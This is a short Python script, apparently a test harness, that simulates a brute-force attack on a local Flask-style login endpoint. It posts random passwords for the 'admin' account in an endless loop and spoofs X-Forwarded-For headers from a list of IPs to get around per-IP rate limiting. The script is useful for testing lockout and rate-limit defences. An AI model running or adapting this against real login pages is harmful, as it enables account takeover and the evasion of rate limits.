import requests
import time
import random

url = "http://127.0.0.1:5000/login"

attacker_ips = [
    "192.168.1.100",
    "192.168.1.101",
    "10.0.0.55",
    "172.16.0.24",
    "192.168.1.200",
    "10.0.0.42"
]

print("Starting simulated Brute Force Attack...")

while True:
    ip = random.choice(attacker_ips)
    headers = {
        "x-forwarded-for": ip
    }
    
    try:
        response = requests.post(url, data={
            "user": "admin",
            "pass": f"password_{random.randint(1000, 9999)}"
        }, headers=headers)
        
        status = response.status_code
        if status == 429:
            print(f"[{ip}] RATE LIMITED! Slowing down...")
            time.sleep(1)
        elif status == 403:
            print(f"[{ip}] BLOCKED or LOCKED!")
        else: pass
            
    except Exception as e:
        print("Request failed")

    # Realistic delay
    time.sleep(random.uniform(0.05, 0.2))
    
print("Attack simulation finished.")